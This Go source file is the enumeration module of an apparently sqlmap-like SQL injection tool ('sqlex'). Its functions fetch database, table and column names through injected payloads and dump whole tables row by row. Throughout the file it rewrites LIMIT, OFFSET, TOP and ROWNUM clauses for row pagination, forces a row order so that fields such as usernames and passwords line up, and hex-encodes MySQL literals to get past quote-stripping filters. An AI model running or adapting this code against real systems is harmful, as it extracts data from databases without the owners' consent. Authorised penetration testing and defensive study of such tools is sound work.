package enumeration

import (
	"context"
	"encoding/hex"
	"fmt"
	"net/http"
	"regexp"
	"strconv"
	"strings"

	"github.com/SobhanYasami/sqlex/internal/config"
	"github.com/SobhanYasami/sqlex/internal/payloads"
	"github.com/SobhanYasami/sqlex/internal/request"
)

// EnumResult wraps a list of string results from an enumeration operation.
type EnumResult struct {
	OK     bool
	Error  string
	Result []string
}

// FetchDBs enumerates all database names.
func (e *Enumerator) FetchDBs(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	base, attack01 *request.HTTPResponse,
	headers http.Header,
	param request.Parameter,
	injectionType, vector, vectorType, sessionPath string,
	start, stop int,
) (EnumResult, error) {
	backend := rs.GetBackend()
	ectx := baseEctx(cfg, rs, base, attack01, headers, param, injectionType, vector, vectorType, sessionPath)

	// Step 1: fetch count
	countPLs := payloads.DBsCountPL[backend]
	countRes, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, countPLs, "dbs_count", false)
	total := 0
	if err == nil && countRes.OK && isDigit(countRes.Result) {
		total, _ = strconv.Atoi(strings.TrimSpace(countRes.Result))
	}

	// Step 2: find working name payload
	namePLs := payloads.DBsNamesPL[backend]
	guess, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, namePLs, "", true)
	if err != nil || !guess.OK {
		return EnumResult{Error: "no working db name payload"}, nil
	}
	pl := insertOffsetPlaceholder(guess.Payload, backend)

	effectiveStop := total
	if stop > 0 && stop < total {
		effectiveStop = stop
	}
	if effectiveStop == 0 {
		effectiveStop = 20 // fallback for MSSQL DB_NAME style
	}
	if start > 0 {
		start = start - 1
	}

	var results []string
	nullCount := 0
	for offset := start; offset < effectiveStop; offset++ {
		if nullCount >= 3 {
			break
		}
		curPL := renderOffset(pl, backend, offset)
		res, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, []string{curPL},
			fmt.Sprintf("db_%d", offset), false)
		if err != nil || !res.OK {
			nullCount++
			continue
		}
		if !contains(results, res.Result) {
			results = append(results, res.Result)
		}
	}

	return EnumResult{OK: len(results) > 0, Result: results}, nil
}

// FetchTables enumerates table names for a given database.
func (e *Enumerator) FetchTables(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	base, attack01 *request.HTTPResponse,
	headers http.Header,
	param request.Parameter,
	injectionType, vector, vectorType, sessionPath string,
	database string,
	start, stop int,
) (EnumResult, error) {
	backend := rs.GetBackend()
	ectx := baseEctx(cfg, rs, base, attack01, headers, param, injectionType, vector, vectorType, sessionPath)

	countPLs := substituteDB(payloads.TblsCountPL[backend], backend, database)
	countRes, _ := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, countPLs,
		fmt.Sprintf("tbls_count_%s", database), false)
	total := 0
	if countRes.OK && isDigit(countRes.Result) {
		total, _ = strconv.Atoi(strings.TrimSpace(countRes.Result))
	}

	namePLs := substituteDB(payloads.TblsNamesPL[backend], backend, database)
	guess, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, namePLs, "", true)
	if err != nil || !guess.OK {
		return EnumResult{Error: "no working table name payload"}, nil
	}
	pl := insertOffsetPlaceholder(guess.Payload, backend)

	effectiveStop := total
	if stop > 0 && stop < total {
		effectiveStop = stop
	}
	if effectiveStop == 0 {
		effectiveStop = 50
	}
	if start > 0 {
		start = start - 1
	}

	var results []string
	nullCount := 0
	for offset := start; offset < effectiveStop; offset++ {
		if nullCount >= 3 {
			break
		}
		curPL := renderOffset(pl, backend, offset)
		res, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, []string{curPL},
			fmt.Sprintf("tbl_%s_%d", database, offset), false)
		if err != nil || !res.OK {
			nullCount++
			continue
		}
		if !contains(results, res.Result) {
			results = append(results, res.Result)
		}
	}
	return EnumResult{OK: len(results) > 0, Result: results}, nil
}

// FetchColumns enumerates column names for a given table.
func (e *Enumerator) FetchColumns(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	base, attack01 *request.HTTPResponse,
	headers http.Header,
	param request.Parameter,
	injectionType, vector, vectorType, sessionPath string,
	database, table string,
	start, stop int,
) (EnumResult, error) {
	backend := rs.GetBackend()
	ectx := baseEctx(cfg, rs, base, attack01, headers, param, injectionType, vector, vectorType, sessionPath)

	countPLs := substituteDBTable(payloads.ColsCountPL[backend], backend, database, table)
	countRes, _ := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, countPLs,
		fmt.Sprintf("cols_count_%s_%s", database, table), false)
	total := 0
	if countRes.OK && isDigit(countRes.Result) {
		total, _ = strconv.Atoi(strings.TrimSpace(countRes.Result))
	}

	namePLs := substituteDBTable(payloads.ColsNamesPL[backend], backend, database, table)
	guess, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, namePLs, "", true)
	if err != nil || !guess.OK {
		return EnumResult{Error: "no working column name payload"}, nil
	}
	pl := insertOffsetPlaceholder(guess.Payload, backend)

	effectiveStop := total
	if stop > 0 && stop < total {
		effectiveStop = stop
	}
	if effectiveStop == 0 {
		effectiveStop = 50
	}
	if start > 0 {
		start = start - 1
	}

	var results []string
	nullCount := 0
	for offset := start; offset < effectiveStop; offset++ {
		if nullCount >= 3 {
			break
		}
		curPL := renderOffset(pl, backend, offset)
		res, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, []string{curPL},
			fmt.Sprintf("col_%s_%s_%d", database, table, offset), false)
		if err != nil || !res.OK {
			nullCount++
			continue
		}
		if !contains(results, res.Result) {
			results = append(results, res.Result)
		}
	}
	return EnumResult{OK: len(results) > 0, Result: results}, nil
}

// CountRecords returns the number of rows in a table. --count advertised this
// but nothing implemented it, so the flag ran the enumeration gate and then
// printed nothing at all.
func (e *Enumerator) CountRecords(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	base, attack01 *request.HTTPResponse,
	headers http.Header,
	param request.Parameter,
	injectionType, vector, vectorType, sessionPath string,
	database, table string,
) (int, error) {
	backend := rs.GetBackend()
	ectx := baseEctx(cfg, rs, base, attack01, headers, param, injectionType, vector, vectorType, sessionPath)
	countPLs := substituteDBTable(payloads.RecsCountPL[backend], backend, database, table)
	if len(countPLs) == 0 {
		return 0, fmt.Errorf("no record-count payloads for backend %s", backend)
	}
	res, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, countPLs,
		fmt.Sprintf("recs_count_%s_%s", database, table), false)
	if err != nil {
		return 0, err
	}
	if !res.OK || !isDigit(res.Result) {
		return 0, fmt.Errorf("could not retrieve entry count for %s.%s", database, table)
	}
	return strconv.Atoi(strings.TrimSpace(res.Result))
}

// DumpTable dumps all records for given columns from a table.
// Returns slice of rows, each row is a map[column]value.
func (e *Enumerator) DumpTable(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	base, attack01 *request.HTTPResponse,
	headers http.Header,
	param request.Parameter,
	injectionType, vector, vectorType, sessionPath string,
	database, table string,
	columns []string,
	start, stop int,
) ([]map[string]string, error) {
	backend := rs.GetBackend()
	ectx := baseEctx(cfg, rs, base, attack01, headers, param, injectionType, vector, vectorType, sessionPath)

	// Get row count
	countPLs := substituteDBTable(payloads.RecsCountPL[backend], backend, database, table)
	countRes, _ := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, countPLs,
		fmt.Sprintf("recs_count_%s_%s", database, table), false)
	total := 0
	if countRes.OK && isDigit(countRes.Result) {
		total, _ = strconv.Atoi(strings.TrimSpace(countRes.Result))
	}
	if total == 0 {
		return nil, nil
	}
	effectiveStop := total
	if stop > 0 && stop < total {
		effectiveStop = stop
	}
	if start > 0 {
		start = start - 1
	}

	var rows []map[string]string
	dumpPLs := payloads.RecsDumpPL[backend]

	for offset := start; offset < effectiveStop; offset++ {
		row := make(map[string]string, len(columns))
		for _, col := range columns {
			pls := buildDumpPayloads(dumpPLs, backend, database, table, col, columns, offset)
			res, err := e.extractor.FetchCharacters(ctx, cfg, rs, client, ectx, pls,
				fmt.Sprintf("dump_%s_%s_%s_%d", database, table, col, offset), false)
			if err != nil || !res.OK {
				row[col] = "NULL"
			} else {
				row[col] = res.Result
			}
		}
		rows = append(rows, row)
	}
	return rows, nil
}

// Helpers

func isDigit(s string) bool {
	s = strings.TrimSpace(s)
	if s == "" {
		return false
	}
	for _, r := range s {
		if r < '0' || r > '9' {
			return false
		}
	}
	return true
}

func contains(slice []string, s string) bool {
	for _, v := range slice {
		if v == s {
			return true
		}
	}
	return false
}

// Row-pagination rewrites. The stored payloads pin the first row (LIMIT 0,1 /
// OFFSET 0 / TOP 0 / LIMIT=1); these turn the pinned index into an {offset}
// token so a payload can be re-rendered for every row.
var (
	// MySQL: "LIMIT 0,1" -- optionally with an inline comment after LIMIT.
	reMySQLLimit = regexp.MustCompile(`(?i)(LIMIT\s*(?:/\*.*?\*/)?\s*)\d+(\s*,\s*)\d+`)
	// PostgreSQL: "OFFSET 0 LIMIT 1"
	rePgOffset = regexp.MustCompile(`(?i)(OFFSET\s+)\d+`)
	// MSSQL: the "NOT IN (SELECT TOP 0 ...)" skip-list count.
	reMSSQLTop = regexp.MustCompile(`(?i)(NOT IN\s*\(\s*SELECT\s+TOP\s+)\d+`)
	// Oracle: the ROWNUM alias filter "WHERE LIMIT=1"
	reOracleRownum = regexp.MustCompile(`(?i)(WHERE\s+LIMIT\s*=\s*)\d+`)
)

// insertOffsetPlaceholder rewrites the row-pinning clause of a payload into an
// {offset} token so the caller can iterate rows. Payloads that already carry
// the token are returned untouched.
func insertOffsetPlaceholder(pl, backend string) string {
	if strings.Contains(pl, "{offset}") {
		return pl
	}
	switch backend {
	case "MySQL":
		return reMySQLLimit.ReplaceAllString(pl, "${1}{offset}${2}1")
	case "PostgreSQL":
		return rePgOffset.ReplaceAllString(pl, "${1}{offset}")
	case "Microsoft SQL Server":
		return reMSSQLTop.ReplaceAllString(pl, "${1}{offset}")
	case "Oracle":
		return reOracleRownum.ReplaceAllString(pl, "${1}{offset}")
	}
	return pl
}

// renderOffset substitutes a 0-based row index into an {offset} payload,
// converting to the backend's native indexing (Oracle's ROWNUM is 1-based).
func renderOffset(pl, backend string, offset int) string {
	n := offset
	if backend == "Oracle" {
		n = offset + 1
	}
	return strings.ReplaceAll(pl, "{offset}", strconv.Itoa(n))
}

// A {db}/{tbl} token is a *string literal* when it sits directly after a
// comparison ("TABLE_SCHEMA={db}", "SCHEMANAME LIKE {db}", "IN({db})") and an
// *identifier* everywhere else ("{db}.{tbl}", "FROM {tbl}"). Substituting the
// bare name into a literal position yields "TABLE_SCHEMA=shop", which the DBMS
// reads as a column reference -- the query errors and the inference always
// returns false.
var reLiteralCtx = regexp.MustCompile(`(?i)(?:=|<>|!=|\bLIKE\b|\bIN\b)\s*\(?\s*$`)

// quoteLiteral renders a value as a string literal for the backend. MySQL gets
// a hex literal, which needs no quotes and survives quote-stripping filters.
func quoteLiteral(backend, value string) string {
	if backend == "MySQL" {
		return "0x" + hex.EncodeToString([]byte(value))
	}
	return "'" + strings.ReplaceAll(value, "'", "''") + "'"
}

// substituteToken replaces every {token} in pl, choosing literal or identifier
// form per occurrence. A token the template already wrapped in quotes is filled
// in raw.
func substituteToken(pl, backend, token, value string) string {
	needle := "{" + token + "}"
	var b strings.Builder
	for {
		i := strings.Index(pl, needle)
		if i < 0 {
			b.WriteString(pl)
			return b.String()
		}
		prefix := pl[:i]
		b.WriteString(prefix)
		switch {
		case strings.HasSuffix(prefix, "'"), strings.HasSuffix(prefix, `"`):
			b.WriteString(strings.ReplaceAll(value, "'", "''"))
		case reLiteralCtx.MatchString(prefix):
			b.WriteString(quoteLiteral(backend, value))
		default:
			b.WriteString(value)
		}
		pl = pl[i+len(needle):]
	}
}

// normalizeTokens repairs the "{db.}" spelling found in some Oracle templates.
func normalizeTokens(pl string) string {
	return strings.ReplaceAll(pl, "{db.}", "{db}.")
}

func substituteDB(pls []string, backend, database string) []string {
	out := make([]string, len(pls))
	for i, pl := range pls {
		out[i] = substituteToken(normalizeTokens(pl), backend, "db", database)
	}
	return out
}

func substituteDBTable(pls []string, backend, database, table string) []string {
	out := make([]string, len(pls))
	for i, pl := range pls {
		s := substituteToken(normalizeTokens(pl), backend, "db", database)
		out[i] = substituteToken(s, backend, "tbl", table)
	}
	return out
}

// Row pagination clauses that an ORDER BY must precede.
var (
	reMySQLLimitClause = regexp.MustCompile(`(?i)\s*LIMIT\s*(?:/\*.*?\*/)?\s*\{offset\}\s*,\s*1`)
	rePgOffsetClause   = regexp.MustCompile(`(?i)\s*OFFSET\s+\{offset\}`)
	reMSSQLOverOrder   = regexp.MustCompile(`(?i)ORDER BY\s*\(\s*SELECT\s+1\s*\)`)
)

// applyRowOrder pins a deterministic row order onto a dump payload.
//
// Each column of a row is extracted by its own query. Without an ORDER BY the
// DBMS is free to return rows in a different order per query -- MySQL will scan
// a unique index for one column and the primary key for another -- so
// "LIMIT n,1" lands on a different row per column and the reassembled row mixes
// fields from different records. Ordering every per-column query by the same
// full column list makes the n-th row the same record in all of them.
func applyRowOrder(pl, backend string, columns []string) string {
	if len(columns) == 0 {
		return pl
	}
	order := strings.Join(columns, ",")
	switch backend {
	case "MySQL":
		if loc := reMySQLLimitClause.FindStringIndex(pl); loc != nil {
			return pl[:loc[0]] + " ORDER BY " + order + pl[loc[0]:]
		}
	case "PostgreSQL":
		if loc := rePgOffsetClause.FindStringIndex(pl); loc != nil {
			return pl[:loc[0]] + " ORDER BY " + order + pl[loc[0]:]
		}
	case "Microsoft SQL Server":
		// the ROW_NUMBER() variant carries a placeholder ORDER BY (SELECT 1)
		if reMSSQLOverOrder.MatchString(pl) {
			return reMSSQLOverOrder.ReplaceAllString(pl, "ORDER BY "+order)
		}
	}
	// Oracle's ROWNUM template has no ordered subquery to hook; left as-is.
	return pl
}

// buildDumpPayloads renders the row-dump query for one column, ordered form
// first and unordered form second.
//
// The ORDER BY exists so that row 3 of the username column and row 3 of the
// password column are the same row -- without it the DBMS may return the heap
// in a different order per request. It also costs one "ORDER BY col,col,..."
// per payload, which a target that truncates its query cannot always afford.
// Offering the unordered form as a fallback means such a target still yields
// its rows; the caller pays for it with row alignment that rests on the DBMS
// returning a stable order, so the ordered form is always tried first.
func buildDumpPayloads(pls []string, backend, database, table, column string, columns []string, offset int) []string {
	if len(pls) == 0 {
		return nil
	}
	pl := normalizeTokens(pls[0])
	pl = substituteToken(pl, backend, "db", database)
	pl = substituteToken(pl, backend, "tbl", table)
	pl = substituteToken(pl, backend, "col", column)
	pl = insertOffsetPlaceholder(pl, backend)
	ordered := renderOffset(applyRowOrder(pl, backend, columns), backend, offset)
	unordered := renderOffset(pl, backend, offset)
	if ordered == unordered {
		return []string{ordered}
	}
	return []string{ordered, unordered}
}
